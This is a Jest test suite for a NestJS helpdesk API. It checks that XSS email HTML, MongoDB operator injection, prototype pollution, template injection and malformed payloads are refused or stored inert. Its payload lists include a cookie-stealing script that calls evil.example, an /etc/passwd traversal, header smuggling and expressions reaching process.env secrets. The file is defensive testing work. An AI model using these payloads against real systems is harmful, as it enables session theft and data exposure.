import type { INestApplication } from "@nestjs/common";
import { Test } from "@nestjs/testing";
import {
  CSRF_HEADER_NAME,
  ErrorEnvelopeSchema,
  IDEMPOTENCY_KEY_HEADER,
  INBOUND_SIGNATURE_HEADER,
  InboundEmailResultSchema,
  KbArticleListResponseSchema,
  MacroRenderSchema,
  MacroSchema,
  MessageListResponseSchema,
  SessionResponseSchema,
  TicketDetailSchema,
  type InboundEmailInput,
} from "@helpharbor/contracts";
import { type Db, MongoClient } from "mongodb";
import { MongoMemoryReplSet } from "mongodb-memory-server";
import request from "supertest";
import type TestAgent from "supertest/lib/agent";
import { AppModule } from "../src/app.module";
import { PasswordService } from "../src/auth/password.service";
import { APP_CONFIG, loadConfig } from "../src/config/env";
import { configureApp } from "../src/configure-app";
import { Collections } from "../src/database/documents";
import { ensureCollections } from "../src/database/schema";
import { signInboundRequest } from "../src/inbound/signature";
import { DEMO_USERS, seedDemoIdentities } from "../src/seed/demo-identities";

/**
 * Input abuse suite (D75): hostile email HTML, MongoDB operator injection,
 * oversized and malformed payloads, and injection strings. Every request must
 * end in a 2xx or a 4xx error envelope (never a 5xx), write nothing it should
 * not, and hand stored text back as inert JSON strings.
 */

const PASSWORD = "nothing gets through";
const SECRET = "test-inbound-secret-0123456789abcdef";
const WEB_ORIGIN = "http://localhost:3000";
const ACME = "acme-cloud@inbound.helpharbor.example";

const demo = (prefix: string) => {
  const user = DEMO_USERS.find((u) => u.email.startsWith(`${prefix}.`));
  if (!user) throw new Error(`no demo user ${prefix}`);
  return user;
};

/** Classic payloads that must reach storage only as text, never as markup or code. */
const INJECTION_STRINGS = [
  "<script>alert(document.cookie)</script>",
  '"><img src=x onerror=alert(1)>',
  "javascript:alert(1)",
  "'; DROP TABLE tickets; --",
  '{"$gt": ""}',
  "$where: function() { return true }",
  "{{ agent.name }} {{customer.email}}",
  "${7*7} #{7*7} <%= 7*7 %>",
  "__proto__[polluted]=yes",
  "=HYPERLINK(\"http://evil.example\",\"x\")",
  "line one\r\nBcc: victim@evil.example",
  "nul\u0000byte",
  "bidi ‮gnp.exe",
  "zero​width",
  "../../../../etc/passwd",
  "%00%0d%0a%3Cscript%3E",
];

/** Email HTML that tries to run code, load remote content or restyle the console. */
const HOSTILE_HTML: Array<[string, string]> = [
  ["script tag", "<p>Hi</p><script>fetch('//evil.example/'+document.cookie)</script>"],
  ["uppercase script", "<SCRIPT SRC=//evil.example/x.js></SCRIPT><p>Hi</p>"],
  ["event handler on allowed tag", '<p onclick="alert(1)" onmouseover="alert(2)">Hi</p>'],
  ["image with onerror", '<img src="x" onerror="alert(1)"><p>Hi</p>'],
  ["javascript link", '<a href="javascript:alert(1)">invoice</a>'],
  ["obfuscated javascript link", '<a href="jav&#x09;ascript:alert(1)">invoice</a><a href=" JaVaScRiPt:alert(2)">two</a>'],
  ["data link", '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">open</a>'],
  ["vbscript link", '<a href="vbscript:msgbox(1)">open</a>'],
  ["protocol-relative link", '<a href="//evil.example/login">sign in</a>'],
  ["svg onload", '<svg onload="alert(1)"><circle r="1"/></svg><p>Hi</p>'],
  ["math/mglyph mutation", "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>"],
  ["iframe", '<iframe src="https://evil.example"></iframe><p>Hi</p>'],
  ["object and embed", '<object data="x.swf"></object><embed src="x.swf"><p>Hi</p>'],
  ["form", '<form action="https://evil.example"><input name="password"><button>Go</button></form>'],
  ["style block", "<style>body{background:url(https://evil.example/track)}</style><p>Hi</p>"],
  ["inline style", '<p style="position:fixed;top:0;left:0;width:100%;height:100%">Hi</p>'],
  ["meta refresh", '<meta http-equiv="refresh" content="0;url=https://evil.example"><p>Hi</p>'],
  ["base tag", '<base href="https://evil.example/"><a href="/reset">reset</a>'],
  ["link stylesheet", '<link rel="stylesheet" href="https://evil.example/x.css"><p>Hi</p>'],
  ["tracking pixel", '<p>Hi</p><img src="https://evil.example/pixel.gif?u=1" width="1" height="1">'],
  ["comment-split script", "<scr<!-- -->ipt>alert(1)</scr<!-- -->ipt><p>Hi</p>"],
  ["nested tag reassembly", "<scr<script>ipt>alert(1)</scr</script>ipt>"],
  ["unclosed attribute", '<p title="x><script>alert(1)</script>">Hi</p>'],
  ["template and noscript", "<template><script>alert(1)</script></template><noscript><img src=x onerror=alert(1)></noscript>"],
  ["srcdoc", '<iframe srcdoc="<script>alert(1)</script>"></iframe>'],
  ["target override", '<a href="https://example.com" target="_self" rel="opener">ok</a>'],
];

describe("input abuse suite (MongoDB replica set)", () => {
  let replSet: MongoMemoryReplSet;
  let client: MongoClient;
  let db: Db;
  let app: INestApplication;
  let seq = 0;

  beforeAll(async () => {
    replSet = await MongoMemoryReplSet.create({ replSet: { count: 1, storageEngine: "wiredTiger" } });
    const uri = replSet.getUri("helpharbor_abuse_test");
    client = await new MongoClient(uri).connect();
    db = client.db();
    await ensureCollections(db);
    await seedDemoIdentities(db, PASSWORD, new PasswordService());

    const config = loadConfig({
      NODE_ENV: "test",
      MONGODB_URI: uri,
      REDIS_URL: "redis://localhost:6379",
      WEB_ORIGIN,
      INBOUND_WEBHOOK_SECRET: SECRET,
    });
    const moduleRef = await Test.createTestingModule({ imports: [AppModule] })
      .overrideProvider(APP_CONFIG)
      .useValue(config)
      .compile();
    app = configureApp(moduleRef.createNestApplication({ rawBody: true }), config);
    await app.init();
  });

  afterAll(async () => {
    await app?.close();
    await client?.close();
    await replSet?.stop();
  });

  const http = () => request(app.getHttpServer());
  const count = (name: string, filter: object = {}) => db.collection(name).countDocuments(filter);
  const errorCode = (body: unknown) => ErrorEnvelopeSchema.parse(body).error.code;

  /** A 4xx with the standard error envelope: the request was refused, not crashed on. */
  function expectRefused(res: request.Response, status?: number): string {
    if (status !== undefined) expect(res.status).toBe(status);
    expect(res.status).toBeGreaterThanOrEqual(400);
    expect(res.status).toBeLessThan(500);
    expect(res.headers["content-type"]).toMatch(/^application\/json/);
    return errorCode(res.body);
  }

  function mail(overrides: Partial<InboundEmailInput> = {}): InboundEmailInput {
    seq += 1;
    return {
      messageId: `<abuse${seq}.${Date.now()}@mail.northwind.example>`,
      from: { email: "dana.pike@northwind.example", name: "Dana Pike" },
      to: ACME,
      subject: "Invoice question",
      text: "Where can I download last month's invoice?",
      sentAt: new Date(Date.now() - 60_000).toISOString(),
      ...overrides,
    };
  }

  function deliverRaw(raw: string) {
    return http()
      .post("/api/v1/inbound/email")
      .set("Content-Type", "application/json")
      .set(INBOUND_SIGNATURE_HEADER, signInboundRequest(SECRET, raw))
      .send(raw);
  }

  async function newTicket(overrides: Partial<InboundEmailInput> = {}): Promise<string> {
    const res = await deliverRaw(JSON.stringify(mail(overrides)));
    expect(res.status).toBe(201);
    return InboundEmailResultSchema.parse(res.body).ticketId;
  }

  interface Staff {
    agent: TestAgent;
    csrf: string;
  }

  async function signIn(prefix: string): Promise<Staff> {
    const agent = request.agent(app.getHttpServer());
    const res = await agent
      .post("/api/v1/auth/login")
      .set("Origin", WEB_ORIGIN)
      .send({ email: demo(prefix).email, password: PASSWORD, tenantSlug: "acme-cloud" })
      .expect(200);
    return { agent, csrf: SessionResponseSchema.parse(res.body).csrfToken };
  }

  function write(staff: Staff, method: "post" | "put" | "patch" | "delete", path: string) {
    return staff.agent[method](path).set("Origin", WEB_ORIGIN).set(CSRF_HEADER_NAME, staff.csrf);
  }

  async function messages(staff: Staff, ticketId: string) {
    const res = await staff.agent.get(`/api/v1/tickets/${ticketId}/messages`).expect(200);
    return MessageListResponseSchema.parse(res.body).messages;
  }

  async function etagOf(staff: Staff, ticketId: string): Promise<string> {
    const res = await staff.agent.get(`/api/v1/tickets/${ticketId}`).expect(200);
    return String(res.headers.etag);
  }

  describe("XSS in email HTML", () => {
    const FORBIDDEN = [
      /<script/i,
      /<\/?(iframe|object|embed|form|input|button|svg|math|img|style|meta|base|link|template|noscript)\b/i,
      /\son[a-z]+\s*=/i,
      /\sstyle\s*=/i,
      /\ssrc(doc)?\s*=/i,
      /javascript\s*:/i,
      /vbscript\s*:/i,
      /href\s*=\s*"(?!https?:|mailto:)/i,
      /target="_self"|rel="opener"/i,
    ];

    it.each(HOSTILE_HTML)("%s: stored HTML keeps no active content and the text keeps no code", async (_name, html) => {
      const ana = await signIn("ana");
      const ticketId = await newTicket({ html, text: undefined });
      const [first] = await messages(ana, ticketId);
      expect(first).toBeDefined();
      for (const pattern of FORBIDDEN) expect(first!.bodyHtml ?? "").not.toMatch(pattern);
      // Script and style contents never leak into the text either (leftover tag fragments are just text).
      expect(first!.bodyText).not.toMatch(/document\.cookie|evil\.example\/(track|x\.js)|onerror/);
      for (const href of (first!.bodyHtml ?? "").matchAll(/<a [^>]*>/g)) {
        expect(href[0]).toContain('rel="noopener noreferrer nofollow"');
        expect(href[0]).toContain('target="_blank"');
      }
    });

    it("keeps the subject and sender name as plain strings in JSON", async () => {
      const ana = await signIn("ana");
      const subject = '<img src=x onerror=alert(1)> Refund "now"';
      const ticketId = await newTicket({ subject, from: { email: "tag.lover@northwind.example", name: "<b>Dana</b>" } });
      const res = await ana.agent.get(`/api/v1/tickets/${ticketId}`).expect(200);
      expect(res.headers["content-type"]).toMatch(/^application\/json/);
      const detail = TicketDetailSchema.parse(res.body);
      expect(detail.subject).toBe(subject);
      expect(detail.customer.displayName).toBe("<b>Dana</b>");
    });
  });

  describe("MongoDB operator injection", () => {
    it.each([
      ["operator as email", { email: { $gt: "" }, password: PASSWORD }],
      ["operator as password", { email: demo("ana").email, password: { $ne: null } }],
      ["regex as email", { email: { $regex: ".*" }, password: PASSWORD }],
      ["operator as workspace", { email: demo("ana").email, password: PASSWORD, tenantSlug: { $gt: "" } }],
      ["$where key", { email: demo("ana").email, password: PASSWORD, $where: "return true" }],
      ["array of passwords", { email: demo("ana").email, password: [PASSWORD, "x"] }],
    ])("login refuses %s without opening a session", async (_name, body) => {
      const before = await count(Collections.sessions);
      const res = await http().post("/api/v1/auth/login").set("Origin", WEB_ORIGIN).send(body);
      expect(expectRefused(res, 400)).toBe("validation_failed");
      expect(res.headers["set-cookie"]).toBeUndefined();
      expect(await count(Collections.sessions)).toBe(before);
    });

    it.each([
      ["/api/v1/tickets?view[$ne]=x"],
      ["/api/v1/tickets?view=active&cursor[$gt]="],
      ["/api/v1/tickets?view=active&view=all"],
      ["/api/v1/tickets?limit[$gt]=0"],
      ["/api/v1/tickets?$where=1"],
      ["/api/v1/kb/articles?q[$regex]=.*"],
      ["/api/v1/kb/articles?status[$in]=draft"],
      ["/api/v1/reports/sla?from[$gt]=2026-01-01"],
    ])("query %s is refused as invalid", async (path) => {
      const marta = await signIn("marta");
      expect(expectRefused(await marta.agent.get(path), 400)).toBe("validation_failed");
    });

    it("refuses a forged cursor that smuggles an operator", async () => {
      const ana = await signIn("ana");
      const forged = Buffer.from(
        JSON.stringify({ s: "queue:active", at: { $gt: 0 }, id: "6741a0000000000000000101" }),
      ).toString("base64url");
      expect(expectRefused(await ana.agent.get(`/api/v1/tickets?cursor=${forged}`), 400)).toBe("invalid_cursor");
    });

    it("searches the knowledge base literally, not as a pattern", async () => {
      const luis = await signIn("luis");
      await write(luis, "post", "/api/v1/kb/articles")
        .send({ title: "Reset a password", bodyMarkdown: "Open **Settings**." })
        .expect(201);
      for (const q of [".*", "^R", "(a|b)+$", "[", "\\"]) {
        const res = await luis.agent.get(`/api/v1/kb/articles?q=${encodeURIComponent(q)}`).expect(200);
        expect(KbArticleListResponseSchema.parse(res.body).articles).toEqual([]);
      }
      const hit = await luis.agent.get("/api/v1/kb/articles?q=reset").expect(200);
      expect(KbArticleListResponseSchema.parse(hit.body).articles).toHaveLength(1);
    });

    it.each([
      ["status operator", { status: { $in: ["solved"] } }],
      ["assignee operator", { assigneeId: { $ne: null } }],
      ["update operator key", { $set: { status: "closed" } }],
      ["extra field", { priority: "high", tenantId: "6741a0000000000000000999" }],
    ])("ticket update refuses %s and changes nothing", async (_name, body) => {
      const ana = await signIn("ana");
      const ticketId = await newTicket();
      const etag = await etagOf(ana, ticketId);
      const before = await db.collection(Collections.tickets).findOne({});
      const res = await write(ana, "patch", `/api/v1/tickets/${ticketId}`).set("If-Match", etag).send(body);
      expect(expectRefused(res, 400)).toBe("validation_failed");
      expect(await db.collection(Collections.tickets).findOne({})).toEqual(before);
    });

    it.each([
      ["/api/v1/tickets/%7B%22%24ne%22%3A1%7D"],
      ["/api/v1/tickets/[$ne]=1"],
      ["/api/v1/tickets/6741a0000000000000000101'%20||%20'1'=='1"],
      ["/api/v1/macros/%24where"],
      ["/api/v1/kb/articles/%7B%7D"],
    ])("path id %s answers not found", async (path) => {
      const ana = await signIn("ana");
      expect(expectRefused(await ana.agent.get(path), 404)).toBe("not_found");
    });

    it("never lets a __proto__ key pollute objects", async () => {
      const ana = await signIn("ana");
      const ticketId = await newTicket();
      const etag = await etagOf(ana, ticketId);
      const raw = '{"priority":"high","__proto__":{"polluted":"yes"},"constructor":{"prototype":{"polluted":"yes"}}}';
      const res = await write(ana, "patch", `/api/v1/tickets/${ticketId}`)
        .set("If-Match", etag)
        .set("Content-Type", "application/json")
        .send(raw);
      expectRefused(res, 400);
      expect(({} as Record<string, unknown>).polluted).toBeUndefined();
      expect((Object.prototype as Record<string, unknown>).polluted).toBeUndefined();
    });
  });

  describe("oversized and malformed payloads", () => {
    it("refuses a body over the JSON limit before checking the password", async () => {
      const res = await http()
        .post("/api/v1/auth/login")
        .set("Origin", WEB_ORIGIN)
        .send({ email: demo("ana").email, password: "p".repeat(200_000) });
      expect(expectRefused(res, 413)).toBe("payload_too_large");
    });

    it("refuses an oversized reply and stores nothing", async () => {
      const ana = await signIn("ana");
      const ticketId = await newTicket();
      const before = await count(Collections.messages);
      const res = await write(ana, "post", `/api/v1/tickets/${ticketId}/messages`)
        .set("If-Match", await etagOf(ana, ticketId))
        .set(IDEMPOTENCY_KEY_HEADER, "abuse-oversized")
        .send({ kind: "public", bodyText: "x".repeat(150_000) });
      expect(expectRefused(res, 413)).toBe("payload_too_large");
      expect(await count(Collections.messages)).toBe(before);
    });

    it("refuses a reply just over the text limit with a field error", async () => {
      const ana = await signIn("ana");
      const ticketId = await newTicket();
      const res = await write(ana, "post", `/api/v1/tickets/${ticketId}/messages`)
        .set("If-Match", await etagOf(ana, ticketId))
        .set(IDEMPOTENCY_KEY_HEADER, "abuse-long")
        .send({ kind: "public", bodyText: "y".repeat(60_000) });
      expect(expectRefused(res, 400)).toBe("validation_failed");
      expect(ErrorEnvelopeSchema.parse(res.body).error.details).toEqual(
        expect.arrayContaining([expect.objectContaining({ path: "bodyText" })]),
      );
    });

    it.each([
      ["deeply nested arrays", "[".repeat(40_000) + "]".repeat(40_000)],
      ["deeply nested objects", '{"a":'.repeat(15_000) + "1" + "}".repeat(15_000)],
      ["truncated JSON", '{"email": "ana.agent@acme-cloud.example", "password": "'],
      ["trailing garbage", '{"email":"a@b.example","password":"x"} {}'],
      ["bare string", '"just a string"'],
      ["number", "42"],
      ["null", "null"],
      ["invalid UTF-8 escape", '{"email":"\\ud800@b.example","password":"x"}'],
    ])("login answers %s with a 4xx", async (_name, raw) => {
      const res = await http()
        .post("/api/v1/auth/login")
        .set("Origin", WEB_ORIGIN)
        .set("Content-Type", "application/json")
        .send(raw);
      expectRefused(res);
    });

    it.each([
      ["a form post", "application/x-www-form-urlencoded"],
      ["a text body", "text/plain"],
      ["multipart", "multipart/form-data; boundary=x"],
    ])("refuses %s on a JSON route without signing in", async (_name, type) => {
      const form = `email=${encodeURIComponent(demo("ana").email)}&password=${encodeURIComponent(PASSWORD)}`;
      const res = await http().post("/api/v1/auth/login").set("Origin", WEB_ORIGIN).set("Content-Type", type).send(form);
      expect(expectRefused(res, 415)).toBe("unsupported_media_type");
      expect(res.headers["set-cookie"]).toBeUndefined();
    });

    it("refuses a write with a form body even with a valid session and CSRF token", async () => {
      const ana = await signIn("ana");
      const ticketId = await newTicket();
      const res = await write(ana, "patch", `/api/v1/tickets/${ticketId}`)
        .set("If-Match", await etagOf(ana, ticketId))
        .set("Content-Type", "application/x-www-form-urlencoded")
        .send("priority=urgent");
      expect(expectRefused(res, 415)).toBe("unsupported_media_type");
      const detail = TicketDetailSchema.parse((await ana.agent.get(`/api/v1/tickets/${ticketId}`)).body);
      expect(detail.priority).not.toBe("urgent");
    });

    it("never quotes the body back in a parse error", async () => {
      const res = await http()
        .post("/api/v1/auth/login")
        .set("Origin", WEB_ORIGIN)
        .set("Content-Type", "application/json")
        .send('{"email":"<script>x</script>", oops');
      expect(expectRefused(res, 400)).toBe("bad_request");
      expect(JSON.stringify(res.body)).not.toMatch(/script|oops/);
    });

    it("refuses an over-long search term and a huge page size", async () => {
      const ana = await signIn("ana");
      expectRefused(await ana.agent.get(`/api/v1/kb/articles?q=${"q".repeat(500)}`), 400);
      expectRefused(await ana.agent.get("/api/v1/tickets?limit=100000000"), 400);
      expectRefused(await ana.agent.get("/api/v1/tickets?limit=-1"), 400);
      expectRefused(await ana.agent.get("/api/v1/tickets?limit=1e3"), 400);
    });
  });

  describe("injection strings", () => {
    it.each(INJECTION_STRINGS.map((s) => [JSON.stringify(s), s] as const))(
      "reply %s is stored and returned verbatim as text",
      async (_label, text) => {
        const ana = await signIn("ana");
        const ticketId = await newTicket();
        const res = await write(ana, "post", `/api/v1/tickets/${ticketId}/messages`)
          .set("If-Match", await etagOf(ana, ticketId))
          .set(IDEMPOTENCY_KEY_HEADER, `abuse-${++seq}`)
          .send({ kind: "internal", bodyText: `note: ${text}` });
        expect(res.status).toBe(201);
        const stored = (await messages(ana, ticketId)).find((m) => m.kind === "internal");
        expect(stored?.bodyText).toBe(`note: ${text}`.replace(/\r\n?/g, "\n"));
        expect(stored?.bodyHtml ?? null).toBeNull();
      },
    );

    it.each(INJECTION_STRINGS.map((s) => [JSON.stringify(s), s] as const))(
      "inbound subject %s is kept as text and the ticket stays usable",
      async (_label, text) => {
        const ana = await signIn("ana");
        const ticketId = await newTicket({ subject: `Help ${text}`, text: `Body ${text}` });
        const detail = TicketDetailSchema.parse((await ana.agent.get(`/api/v1/tickets/${ticketId}`).expect(200)).body);
        expect(detail.subject).toContain("Help ");
        const list = await ana.agent.get("/api/v1/tickets?view=all").expect(200);
        expect(list.body.tickets.some((t: { id: string }) => t.id === ticketId)).toBe(true);
      },
    );

    it("never expands template syntax that arrives inside customer data", async () => {
      const luis = await signIn("luis");
      const macroRes = await write(luis, "post", "/api/v1/macros")
        .send({ name: "Greeting", bodyText: "Hi {{ customer.name }}, this is {{ agent.name }}." })
        .expect(201);
      const macro = MacroSchema.parse(macroRes.body);
      const ticketId = await newTicket({
        from: { email: "mallory@northwind.example", name: "{{ agent.email }} ${process.env.SESSION_SECRET}" },
      });
      const rendered = MacroRenderSchema.parse(
        (await luis.agent.get(`/api/v1/tickets/${ticketId}/macros/${macro.id}/render`).expect(200)).body,
      );
      expect(rendered.bodyText).toBe(
        "Hi {{ agent.email }} ${process.env.SESSION_SECRET}, this is Luis Ortega.",
      );
    });

    it("refuses macro templates that try to reach outside the variable list", async () => {
      const luis = await signIn("luis");
      for (const bodyText of [
        "{{ constructor.constructor('return process')() }}",
        "{{ __proto__ }}",
        "{{ customer.__proto__.polluted }}",
        "{{#each users}}{{/each}}",
        "{{ process.env.MONGODB_URI }}",
      ]) {
        const res = await write(luis, "post", "/api/v1/macros").send({ name: `Bad ${++seq}`, bodyText });
        expect(expectRefused(res, 400)).toBe("validation_failed");
      }
    });
  });

  describe("responses", () => {
    it("never echo request input in error messages for unknown routes", async () => {
      const res = await http().get("/api/v1/<script>alert(1)</script>");
      expectRefused(res, 404);
      expect(JSON.stringify(res.body)).not.toContain("script");
    });

    it("send headers that stop browsers sniffing or framing API responses", async () => {
      const res = await http().get("/api/v1/health");
      expect(res.headers["x-content-type-options"]).toBe("nosniff");
      expect(res.headers["x-frame-options"]).toBe("DENY");
      expect(res.headers["content-security-policy"]).toBe("default-src 'none'; frame-ancestors 'none'");
      expect(res.headers["referrer-policy"]).toBe("no-referrer");
      expect(res.headers["x-powered-by"]).toBeUndefined();
    });
  });
});
